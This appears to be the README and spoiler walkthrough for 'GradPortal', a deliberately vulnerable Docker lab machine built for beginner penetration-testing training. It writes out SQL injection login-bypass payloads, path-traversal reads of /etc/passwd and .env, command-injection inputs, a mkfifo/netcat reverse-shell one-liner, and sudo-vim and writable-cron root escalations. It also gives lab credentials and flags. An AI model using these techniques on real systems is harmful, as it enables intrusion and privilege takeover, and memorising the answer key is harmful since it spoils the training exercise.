# GradPortal — HTB-Style Beginner Training Machine

> **WARNING:** This machine is intentionally vulnerable. Run it only in a local or isolated lab environment. Never expose it to the internet or a shared network.

---

## Build & Run

```bash
docker compose up --build
```

| Host Port | Service |
|-----------|---------|
| 8080      | Web application (HTTP) |
| 2222      | SSH |

Access the web app at `http://localhost:8080`.  
SSH: `ssh developer@localhost -p 2222`

To stop and clean up:

```bash
docker compose down
```

---

## Learning Objectives

- Port and service enumeration with `nmap`
- Web directory enumeration with `gobuster` / `feroxbuster`
- Reading and using `robots.txt`
- Identifying and exploiting SQL injection (login bypass)
- Discovering credentials from web application output
- SSH access with discovered credentials
- Linux privilege escalation via misconfigured `sudo` rules

---

## Spoiler-Free Hints

1. **Enumeration is everything.** Start with a full port scan.
2. **Not every useful page is linked from the homepage.** Look harder.
3. **Developers sometimes leave notes behind.** Check standard metadata files.
4. **Login forms are only as safe as their queries.**
5. **After getting a shell, always check what the user can run.**

---

## Full Walkthrough

<details>
<summary>⚠️ Spoilers — click to expand</summary>

### 1. Port Scan

```bash
nmap -sC -sV -p- <target>
```

Expected open ports:
- `22/tcp` — OpenSSH
- `80/tcp` — HTTP (Flask)

---

### 2. Web Enumeration

Visit the homepage. No login link is visible.

Check `robots.txt`:

```
http://localhost:8080/robots.txt
```

Disallowed paths leaked:
- `/admin_login`
- `/dev_notes`
- `/backup.zip`

Run a directory scan to confirm:

```bash
gobuster dir -u http://localhost:8080/ -w /usr/share/wordlists/dirb/common.txt
```

---

### 3. SQL Injection — Login Bypass

Navigate to `http://localhost:8080/admin_login`.

Use either payload as the username (any password):

```
admin' --
```
or
```
' OR '1'='1' --
```

You are redirected to `/admin`.

---

### 4. Credential Discovery

The admin dashboard displays:

```
Username: developer
Password: Summer2026!
```

---

### 5. SSH Access & User Flag

```bash
ssh developer@localhost -p 2222
# password: Summer2026!

cat /home/developer/user.txt
# HTB{easy_user_flag_gradportal}
```

---

### 6. Privilege Escalation

Check sudo permissions:

```bash
sudo -l
# (root) NOPASSWD: /usr/bin/vim
```

Escalate via GTFOBins:

```bash
sudo vim
# Inside vim:
:!/bin/bash
```

---

### 7. Root Flag

```bash
cat /root/root.txt
# HTB{easy_root_flag_gradportal}
```

---

### Optional Paths

**Path traversal / LFI:**
```
http://localhost:8080/view?file=../../app/.env
http://localhost:8080/view?file=../../etc/passwd
```

**Backup archive (alternate cred discovery):**
```bash
wget http://localhost:8080/backup.zip
unzip backup.zip
cat .env
```

**Exposed .git history:**
```bash
find / -name "*.git" 2>/dev/null
git log --all --oneline
git show HEAD~1
```

**Command injection (admin/diagnostics):**
```
127.0.0.1; id
127.0.0.1; whoami
```

**Secondary privesc — root password in env file:**
```bash
find / -name "*.env" 2>/dev/null
cat /etc/gradportal/.env
su -
# password: RootMePlease2026!
```

### Advanced techniques
**Launching a reverse shell through admin/diagnostics**

Start a local listner on attacking box
```bash
nc -lvnp 4444
```

In the `Host / IP Address` field of admin/diagnostics 

```bash
; rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc <ip of attacking box> 4444 >/tmp/f
```

**Writable cron script:**

Get root to create a Shell with a SUID bit

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /usr/local/bin/backup.sh
# wait ~1 minute
/tmp/rootbash -p
```

</details>

---

## Cleanup

```bash
docker compose down --rmi all --volumes
```
